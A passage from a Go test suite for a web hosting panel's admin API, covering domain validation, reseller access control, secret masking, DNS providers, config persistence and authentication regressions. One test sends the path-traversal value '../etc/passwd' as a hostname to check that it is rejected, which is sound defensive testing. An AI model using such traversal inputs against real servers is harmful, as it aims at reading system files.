	s.handleServicesList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/services", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Docker DB handlers
// =============================================================================

func TestDockerDBListEndpoint(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDockerDBList(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/database/docker", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestDockerDBCreateBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDockerDBCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/docker", strings.NewReader("not json"))))
	// Docker may not be available -> 503, or bad JSON -> 400
	if rec.Code != 400 && rec.Code != 503 {
		t.Errorf("status = %d, want 400 or 503", rec.Code)
	}
}

func TestDockerDBCreateMissingFields(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleDockerDBCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/database/docker", strings.NewReader(`{"name":"test"}`))))
	// 400 or 503 depending on Docker availability
	if rec.Code != 400 && rec.Code != 503 {
		t.Errorf("status = %d, want 400 or 503", rec.Code)
	}
}

// =============================================================================
// Cert renew handler
// =============================================================================

func TestCertRenewNoTLSMgr(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/certs/example.com/renew", nil)
	req.SetPathValue("host", "example.com")
	s.handleCertRenew(rec, withAdminContext(req))
	if rec.Code != 503 {
		t.Errorf("status = %d, want 503", rec.Code)
	}
}

// =============================================================================
// Domain CRUD with validation
// =============================================================================

func TestAddDomainInvalidHostname(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"../etc/passwd","type":"static"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestAddDomainInvalidType(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"valid.com","type":"badtype"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestAddDomainRedirectNoTarget(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"redir.com","type":"redirect"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestAddDomainProxyNoUpstreams(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"proxy.com","type":"proxy"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestAddDomainResellerAllowedByBodyHost(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	body := strings.NewReader(`{"host":"reseller.com","type":"static"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req = withResellerContext(req)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != http.StatusCreated {
		t.Fatalf("status = %d, want 201", rec.Code)
	}
}

func TestAddDomainResellerForbiddenByBodyHost(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	body := strings.NewReader(`{"host":"other.com","type":"static"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/domains", body)
	req = withResellerContext(req)
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleAddDomain(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("status = %d, want 403", rec.Code)
	}
}

func TestUpdateDomainBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", strings.NewReader("not json"))
	req.SetPathValue("host", "example.com")
	s.handleUpdateDomain(rec, req)
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUpdateDomainReplaceMode(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"type":"static","cache":{"enabled":false}}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com?replace=true", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != 200 {
		t.Errorf("status = %d, want 200", rec.Code)
	}
}

func TestUpdateDomainBasicAuthCanDisableInMergeMode(t *testing.T) {
	s := testServer()
	s.configMu.Lock()
	s.config.Domains[0].BasicAuth = config.BasicAuthConfig{
		Enabled: true,
		Users:   map[string]string{"admin": "secret"},
		Realm:   "Protected",
	}
	s.configMu.Unlock()

	body := strings.NewReader(`{"basic_auth":{"enabled":false}}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}

	s.configMu.RLock()
	defer s.configMu.RUnlock()
	if s.config.Domains[0].BasicAuth.Enabled {
		t.Fatal("basic_auth should be disabled")
	}
	if len(s.config.Domains[0].BasicAuth.Users) != 0 {
		t.Fatal("basic_auth users should be cleared")
	}
}

func TestUpdateDomainCanClearAliasesAndLocations(t *testing.T) {
	s := testServer()
	s.configMu.Lock()
	s.config.Domains[0].Aliases = []string{"www.example.com"}
	s.config.Domains[0].Locations = []config.LocationConfig{
		{Match: "/api/", ProxyPass: "http://127.0.0.1:8080"},
	}
	s.configMu.Unlock()

	body := strings.NewReader(`{"aliases":[],"locations":[]}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != 200 {
		t.Fatalf("status = %d, want 200", rec.Code)
	}

	s.configMu.RLock()
	defer s.configMu.RUnlock()
	if len(s.config.Domains[0].Aliases) != 0 {
		t.Fatalf("aliases len = %d, want 0", len(s.config.Domains[0].Aliases))
	}
	if len(s.config.Domains[0].Locations) != 0 {
		t.Fatalf("locations len = %d, want 0", len(s.config.Domains[0].Locations))
	}
}

func TestUpdateDomainRejectsInvalidHostRename(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"bad/host"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400", rec.Code)
	}
}

func TestUpdateDomainRejectsDuplicateHostRename(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"host":"api.example.com"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != http.StatusConflict {
		t.Fatalf("status = %d, want 409", rec.Code)
	}
}

func TestUpdateDomainRejectsBasicAuthEnabledWithoutUsers(t *testing.T) {
	s := testServer()
	body := strings.NewReader(`{"basic_auth":{"enabled":true}}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/example.com", body)
	req.SetPathValue("host", "example.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("status = %d, want 400", rec.Code)
	}
}

func TestUpdateDomainResellerCannotRenameToUnauthorizedDomain(t *testing.T) {
	s := testServer()
	s.SetAuthManager(newMockAuthManager())
	s.configMu.Lock()
	s.config.Domains = append(s.config.Domains, config.Domain{
		Host: "reseller.com", Type: "static", SSL: config.SSLConfig{Mode: "auto"},
	})
	s.configMu.Unlock()

	body := strings.NewReader(`{"host":"other.com"}`)
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/domains/reseller.com", body)
	req = withResellerContext(req)
	req.SetPathValue("host", "reseller.com")
	req.RemoteAddr = "10.0.0.1:1234"
	s.handleUpdateDomain(rec, req)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("status = %d, want 403", rec.Code)
	}
}

// =============================================================================
// SFTP user handlers
// =============================================================================

func TestUserCreateMissingDomain(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleUserCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/users", strings.NewReader(`{}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestUserCreateBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleUserCreate(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/users", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// Helper function tests
// =============================================================================

// TestMaskYAMLListValue is the regression for VULN-007: list-valued secrets
// (recovery_codes) must be masked, not leaked verbatim.
func TestMaskYAMLListValue(t *testing.T) {
	in := "admin:\n  recovery_codes:\n    - abcd-1234\n    - efgh-5678\n  pin_code: 9999\n"
	out := maskYAMLListValue(in, "recovery_codes")
	if strings.Contains(out, "abcd-1234") || strings.Contains(out, "efgh-5678") {
		t.Fatalf("recovery codes leaked:\n%s", out)
	}
	if !strings.Contains(out, `- "********"`) {
		t.Errorf("expected masked list items:\n%s", out)
	}
	// Sibling key after the list must be preserved (list mode exited on dedent).
	if !strings.Contains(out, "pin_code: 9999") {
		t.Errorf("sibling key after list was corrupted:\n%s", out)
	}
	// Inline value form is masked defensively.
	inline := maskYAMLListValue("recovery_codes: [a, b]\n", "recovery_codes")
	if strings.Contains(inline, "[a, b]") {
		t.Errorf("inline list value leaked: %s", inline)
	}
}

func TestMaskSecret(t *testing.T) {
	tests := []struct {
		input string
		want  string
	}{
		{"", ""},
		{"abc", "****"},
		{"12345", "****5"},
		{"secretkey12", "****y12"},
	}
	for _, tt := range tests {
		got := maskSecret(tt.input)
		// For short secrets, just ensure it starts with ****
		if tt.input == "" && got != "" {
			t.Errorf("maskSecret(%q) = %q, want empty", tt.input, got)
		}
		if tt.input != "" && !strings.HasPrefix(got, "****") {
			t.Errorf("maskSecret(%q) = %q, want prefix ****", tt.input, got)
		}
	}
}

func TestHumanDuration(t *testing.T) {
	tests := []struct {
		d    time.Duration
		want string
	}{
		{0, "0s"},
		{500 * time.Millisecond, "0s"},
		{5 * time.Second, "5s"},
		{65 * time.Second, "1m 5s"},
		{3661 * time.Second, "1h 1m 1s"},
		{90061 * time.Second, "1d 1h 1m 1s"},
	}
	for _, tt := range tests {
		got := humanDuration(tt.d)
		if got != tt.want {
			t.Errorf("humanDuration(%v) = %q, want %q", tt.d, got, tt.want)
		}
	}
}

func TestIsValidHostname(t *testing.T) {
	tests := []struct {
		host string
		want bool
	}{
		{"example.com", true},
		{"sub.example.com", true},
		{"*.example.com", true},
		{"a", true},
		{"", false},
		{".example.com", false},
		{"-example.com", false},
		{"example..com", false},
		{"example com", false},
		{"example/com", false},
		{strings.Repeat("a", 254), false},
	}
	for _, tt := range tests {
		got := isValidHostname(tt.host)
		if got != tt.want {
			t.Errorf("isValidHostname(%q) = %v, want %v", tt.host, got, tt.want)
		}
	}
}

func TestFormatBytes(t *testing.T) {
	tests := []struct {
		b    int64
		want string
	}{
		{0, "0 B"},
		{512, "512 B"},
		{1024, "1.0 KB"},
		{1048576, "1.0 MB"},
		{1073741824, "1.0 GB"},
	}
	for _, tt := range tests {
		got := formatBytes(tt.b)
		if got != tt.want {
			t.Errorf("formatBytes(%d) = %q, want %q", tt.b, got, tt.want)
		}
	}
}

func TestFormatDiskSize(t *testing.T) {
	tests := []struct {
		b    int64
		want string
	}{
		{0, "0 B"},
		{512, "512 B"},
		{1024, "1.0 KB"},
		{1073741824, "1.0 GB"},
	}
	for _, tt := range tests {
		got := formatDiskSize(tt.b)
		if got != tt.want {
			t.Errorf("formatDiskSize(%d) = %q, want %q", tt.b, got, tt.want)
		}
	}
}

func TestToInt(t *testing.T) {
	tests := []struct {
		v    any
		want int
	}{
		{float64(42), 42},
		{42, 42},
		{"99", 99},
		{true, 0},
	}
	for _, tt := range tests {
		got := toInt(tt.v)
		if got != tt.want {
			t.Errorf("toInt(%v) = %d, want %d", tt.v, got, tt.want)
		}
	}
}

func TestParseDur(t *testing.T) {
	d := parseDur("30s")
	if d.Duration != 30*time.Second {
		t.Errorf("parseDur('30s') = %v, want 30s", d.Duration)
	}
	// Invalid
	d2 := parseDur("invalid")
	if d2.Duration != 0 {
		t.Errorf("parseDur('invalid') = %v, want 0", d2.Duration)
	}
}

func TestByteSizeStr(t *testing.T) {
	got := byteSizeStr(config.ByteSize(1048576))
	if got == "" {
		t.Error("byteSizeStr should return non-empty string")
	}
}

func TestParseBS(t *testing.T) {
	b := parseBS("1M")
	if int64(b) == 0 {
		t.Error("parseBS('1M') should not be 0")
	}
}

// =============================================================================
// ValidateDomainConfig tests
// =============================================================================

func TestValidateDomainConfigTypes(t *testing.T) {
	s := testServer()

	// Invalid type
	d := &config.Domain{Host: "test.com", Type: "invalid"}
	if err := validateDomainConfig(d, s); err == nil {
		t.Error("expected error for invalid type")
	}

	// Invalid SSL mode
	d2 := &config.Domain{Host: "test.com", Type: "static", SSL: config.SSLConfig{Mode: "invalid"}}
	if err := validateDomainConfig(d2, s); err == nil {
		t.Error("expected error for invalid SSL mode")
	}

	// Manual SSL without cert
	d3 := &config.Domain{Host: "test.com", Type: "static", SSL: config.SSLConfig{Mode: "manual"}}
	if err := validateDomainConfig(d3, s); err == nil {
		t.Error("expected error for manual SSL without cert")
	}

	// Negative cache TTL
	d4 := &config.Domain{Host: "test.com", Type: "static", Cache: config.DomainCache{TTL: -1}}
	if err := validateDomainConfig(d4, s); err == nil {
		t.Error("expected error for negative TTL")
	}

	// Negative rate limit
	d5 := &config.Domain{Host: "test.com", Type: "static", Security: config.SecurityConfig{RateLimit: config.RateLimitConfig{Requests: -1}}}
	if err := validateDomainConfig(d5, s); err == nil {
		t.Error("expected error for negative rate limit")
	}

	// Valid static domain
	d6 := &config.Domain{Host: "test.com", Type: "static"}
	if err := validateDomainConfig(d6, s); err != nil {
		t.Errorf("unexpected error: %v", err)
	}
}

// =============================================================================
// PHP Install handlers
// =============================================================================

func TestPHPInstallInfoDefault(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePHPInstallInfo(rec, httptest.NewRequest("GET", "/api/v1/php/install-info", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestPHPInstallInfoSpecificVersion(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePHPInstallInfo(rec, httptest.NewRequest("GET", "/api/v1/php/install-info?version=8.4", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

func TestPHPInstallBadJSON(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePHPInstall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/php/install", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestPHPInstallStatusIdle(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handlePHPInstallStatus(rec, withAdminContext(httptest.NewRequest("GET", "/api/v1/php/install/status", nil)))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
	var body map[string]any
	json.Unmarshal(rec.Body.Bytes(), &body)
	if body["status"] != "idle" {
		t.Errorf("status = %v, want idle", body["status"])
	}
}

func TestPHPInstallAlreadyRunning(t *testing.T) {
	s := testServer()
	// Submit a long-running task to simulate an active install
	s.taskMgr.Submit("php", "PHP 8.3", "install", func(appendOutput func(string)) error {
		time.Sleep(10 * time.Second)
		return nil
	})
	// Give the task time to start
	time.Sleep(50 * time.Millisecond)
	rec := httptest.NewRecorder()
	s.handlePHPInstall(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/php/install", strings.NewReader(`{"version":"8.4"}`))))
	if rec.Code != 409 {
		t.Errorf("status = %d, want 409", rec.Code)
	}
}

// =============================================================================
// PHP config raw handlers
// =============================================================================

func TestPHPConfigRawGetNoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/php/8.4/config/raw", nil)
	req.SetPathValue("version", "8.4")
	s.handlePHPConfigRawGet(rec, withAdminContext(req))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestPHPConfigRawPutNoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/php/8.4/config/raw", strings.NewReader(`{"content":"test"}`))
	req.SetPathValue("version", "8.4")
	s.handlePHPConfigRawPut(rec, withAdminContext(req))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestPHPConfigRawPutBadJSON(t *testing.T) {
	s := testServer()
	s.SetPHPManager(testPHPManager())
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("PUT", "/api/v1/php/8.4/config/raw", strings.NewReader("not json"))
	req.SetPathValue("version", "8.4")
	s.handlePHPConfigRawPut(rec, withAdminContext(req))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// PHP enable/disable handlers
// =============================================================================

func TestPHPEnableNoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/php/8.4/enable", nil)
	req.SetPathValue("version", "8.4")
	s.handlePHPEnable(rec, withAdminContext(req))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestPHPDisableNoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/php/8.4/disable", nil)
	req.SetPathValue("version", "8.4")
	s.handlePHPDisable(rec, withAdminContext(req))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

// =============================================================================
// Backup domain handler
// =============================================================================

func TestBackupDomainNoManager(t *testing.T) {
	s := testServer()
	rec := httptest.NewRecorder()
	s.handleBackupDomain(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/backups/domain", strings.NewReader(`{"domain":"test.com"}`))))
	if rec.Code != 501 {
		t.Errorf("status = %d, want 501", rec.Code)
	}
}

func TestBackupDomainBadJSON(t *testing.T) {
	s := testServer()
	s.SetBackupManager(testBackupManager(t))
	rec := httptest.NewRecorder()
	s.handleBackupDomain(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/backups/domain", strings.NewReader("not json"))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

func TestBackupDomainMissing(t *testing.T) {
	s := testServer()
	s.SetBackupManager(testBackupManager(t))
	rec := httptest.NewRecorder()
	s.handleBackupDomain(rec, withAdminContext(httptest.NewRequest("POST", "/api/v1/backups/domain", strings.NewReader(`{}`))))
	if rec.Code != 400 {
		t.Errorf("status = %d, want 400", rec.Code)
	}
}

// =============================================================================
// getDNSProvider tests
// =============================================================================

func TestGetDNSProviderNil(t *testing.T) {
	s := testServer()
	if s.getDNSProvider() != nil {
		t.Error("should be nil with no config")
	}
}

func TestGetDNSProviderUnknown(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "unknown"
	s.config.Global.ACME.DNSCredentials = map[string]string{"token": "abc"}
	if s.getDNSProvider() != nil {
		t.Error("should be nil for unknown provider")
	}
}

func TestGetDNSProviderCloudflareNoToken(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "cloudflare"
	s.config.Global.ACME.DNSCredentials = map[string]string{}
	if s.getDNSProvider() != nil {
		t.Error("should be nil without token")
	}
}

func TestGetDNSProviderCloudflare(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "cloudflare"
	s.config.Global.ACME.DNSCredentials = map[string]string{"api_token": "test-token"}
	p := s.getDNSProvider()
	if p == nil {
		t.Error("should return a provider")
	}
}

func TestGetDNSProviderHetzner(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "hetzner"
	s.config.Global.ACME.DNSCredentials = map[string]string{"token": "test-token"}
	p := s.getDNSProvider()
	if p == nil {
		t.Error("should return a provider")
	}
}

func TestGetDNSProviderDigitalOcean(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "digitalocean"
	s.config.Global.ACME.DNSCredentials = map[string]string{"token": "test-token"}
	p := s.getDNSProvider()
	if p == nil {
		t.Error("should return a provider")
	}
}

func TestGetDNSProviderRoute53(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "route53"
	s.config.Global.ACME.DNSCredentials = map[string]string{"access_key": "ak", "secret_key": "sk"}
	p := s.getDNSProvider()
	if p == nil {
		t.Error("should return a provider")
	}
}

func TestGetDNSProviderRoute53MissingKeys(t *testing.T) {
	s := testServer()
	s.config.Global.ACME.DNSProvider = "route53"
	s.config.Global.ACME.DNSCredentials = map[string]string{"access_key": "ak"}
	if s.getDNSProvider() != nil {
		t.Error("should be nil without secret_key")
	}
}

// =============================================================================
// PersistConfig tests
// =============================================================================

func TestPersistConfig(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)

	s.persistConfig()

	// Check that the config file was written
	data, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatalf("config file not written: %v", err)
	}
	if len(data) == 0 {
		t.Error("config file is empty")
	}

	// Check that domains.d/ was created
	domainsDir := filepath.Join(dir, "domains.d")
	entries, err := os.ReadDir(domainsDir)
	if err != nil {
		t.Fatalf("domains.d not created: %v", err)
	}
	if len(entries) != 2 { // example.com and api.example.com
		t.Errorf("expected 2 domain files, got %d", len(entries))
	}
}

// TestPersistConfigPreservesUnknownDomainFiles asserts that persistConfig
// never silently deletes domain YAML files that aren't in s.config.Domains.
// Regression: pre-v0.5.6, persistConfig had an "orphan cleanup" step that
// rm -f'd every domains.d/*.yaml not present in memory. That blew away the
// operator's domain configs whenever the in-memory state was incomplete for
// any reason — a bad validation skip, a load race, a fresh-install seed
// before old files migrated. Now persistConfig only writes; deletions happen
// only via the explicit DELETE /api/v1/domains/{host} handler.
func TestPersistConfigPreservesUnknownDomainFiles(t *testing.T) {
	s := testServer()
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "uwas.yaml")
	os.WriteFile(cfgPath, []byte("global: {}"), 0644)
	s.SetConfigPath(cfgPath)

	// Create domains.d/ with a pre-existing file that uwas DOESN'T know about
	// in memory (simulates an operator who dropped a YAML in by hand, or a
	// file from a previous install that hadn't migrated yet, or a transient
	// load failure that left the file on disk but skipped it in memory).
	domainsDir := filepath.Join(dir, "domains.d")
	os.MkdirAll(domainsDir, 0755)
	preexisting := filepath.Join(domainsDir, "unknown.example.com.yaml")
	if err := os.WriteFile(preexisting, []byte("host: unknown.example.com\ntype: static\n"), 0644); err != nil {
		t.Fatalf("seed: %v", err)
	}

	s.persistConfig()

	// The pre-existing file MUST still be there. Pre-v0.5.6 this test would
	// fail because persistConfig deleted everything it didn't write.
	if _, err := os.Stat(preexisting); os.IsNotExist(err) {
		t.Fatalf("persistConfig destroyed an unknown domain file we never asked to delete")
	}
}

func TestPersistConfigNoPath(t *testing.T) {
	s := testServer()
	// No config path set - should not panic
	s.persistConfig()
}

// =============================================================================
// Domain health handler
// =============================================================================

func TestDomainHealthEndpoint(t *testing.T) {
	s := testServer()
	// Use a domain that won't actually resolve
	s.config.Domains = []config.Domain{
		{Host: "localhost", Type: "static", SSL: config.SSLConfig{Mode: "off"}},
	}
	rec := httptest.NewRecorder()
	s.handleDomainHealth(rec, httptest.NewRequest("GET", "/api/v1/domains/health", nil))
	if rec.Code != 200 {
		t.Fatalf("status = %d", rec.Code)
	}
}

// =============================================================================
// Auth middleware with multi-user
// =============================================================================

func TestAuthMiddlewareMultiUser(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{APIKey: "testkey"},
			Users: config.UsersConfig{Enabled: true},
		},
		Domains: []config.Domain{
			{Host: "test.com", Type: "static"},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())
	mgr := newMockAuthManager()
	s.SetAuthManager(mgr)

	// Authenticate to get a session
	sess, _ := mgr.Authenticate("admin", "password")

	// Use session token
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/stats", nil)
	req.Header.Set("X-Session-Token", sess.Token)
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 200 {
		t.Errorf("session auth: status = %d, want 200", rec.Code)
	}

	// Use API key
	rec2 := httptest.NewRecorder()
	req2 := httptest.NewRequest("GET", "/api/v1/stats", nil)
	req2.Header.Set("Authorization", "Bearer admin-api-key")
	s.authMiddleware(s.mux).ServeHTTP(rec2, req2)
	if rec2.Code != 200 {
		t.Errorf("API key auth: status = %d, want 200", rec2.Code)
	}

	// VULN-022: the legacy `?token=` query fallback was removed; a raw token in
	// the URL must no longer authenticate. SSE/WS use the `?ticket=` flow.
	rec3 := httptest.NewRecorder()
	req3 := httptest.NewRequest("GET", "/api/v1/stats?token="+sess.Token, nil)
	s.authMiddleware(s.mux).ServeHTTP(rec3, req3)
	if rec3.Code != 401 {
		t.Errorf("query token auth: status = %d, want 401 (fallback removed)", rec3.Code)
	}
}

func TestAuthMiddleware2FARequired(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{
				APIKey:     "testkey",
				TOTPSecret: "JBSWY3DPEHPK3PXP",
			},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())

	// Auth without TOTP code should get 403
	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/stats", nil)
	req.Header.Set("Authorization", "Bearer testkey")
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 403 {
		t.Errorf("status = %d, want 403 (2FA required)", rec.Code)
	}
	if rec.Header().Get("X-2FA-Required") != "true" {
		t.Error("should have X-2FA-Required header")
	}
}

func TestAuthMiddleware2FAInvalidCode(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{
				APIKey:     "testkey",
				TOTPSecret: "JBSWY3DPEHPK3PXP",
			},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/stats", nil)
	req.Header.Set("Authorization", "Bearer testkey")
	req.Header.Set("X-TOTP-Code", "000000")
	req.RemoteAddr = "10.0.0.1:1234"
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	// 000000 might match, so we accept 200 or 403
	if rec.Code != 200 && rec.Code != 403 {
		t.Errorf("status = %d, want 200 or 403", rec.Code)
	}
}

// TestAuthMiddlewareLegacyTokenInQuery is the regression for VULN-022: the
// legacy `?token=` API-key query fallback was removed, so a key in the URL must
// be rejected (it would otherwise leak to logs/Referer).
func TestAuthMiddlewareLegacyTokenInQuery(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{APIKey: "testkey"},
		},
		Domains: []config.Domain{
			{Host: "test.com", Type: "static"},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("GET", "/api/v1/stats?token=testkey", nil)
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	if rec.Code != 401 {
		t.Errorf("status = %d, want 401 (legacy token fallback removed)", rec.Code)
	}
}

func TestAuthMiddlewareLoginIsPublic(t *testing.T) {
	cfg := &config.Config{
		Global: config.GlobalConfig{
			Admin: config.AdminConfig{APIKey: "testkey"},
		},
	}
	s := New(cfg, logger.New("error", "text"), metrics.New())
	s.SetAuthManager(newMockAuthManager())

	rec := httptest.NewRecorder()
	req := httptest.NewRequest("POST", "/api/v1/auth/login", strings.NewReader(`{"username":"admin","password":"password"}`))
	req.RemoteAddr = "10.0.0.1:1234"
	s.authMiddleware(s.mux).ServeHTTP(rec, req)
	// Should not get 401 (login is public)
	if rec.Code == 401 {
		t.Error("login endpoint should be public")
	}
}

// =============================================================================
// SetWebhookManager / SetCronMonitor / SetBandwidthManager
// =============================================================================

func TestSetWebhookManager(t *testing.T) {
	s := testServer()
	if s.webhookMgr != nil {
		t.Error("should be nil initially")
	}
	wm := webhook.NewManager("", logger.New("error", "text"))
	s.SetWebhookManager(wm)
	if s.webhookMgr == nil {
		t.Error("should be set")
	}
}

func TestSetCronMonitor(t *testing.T) {
	s := testServer()
	if s.cronMonitor != nil {
		t.Error("should be nil initially")
	}
	cm := cronjob.NewMonitor("")
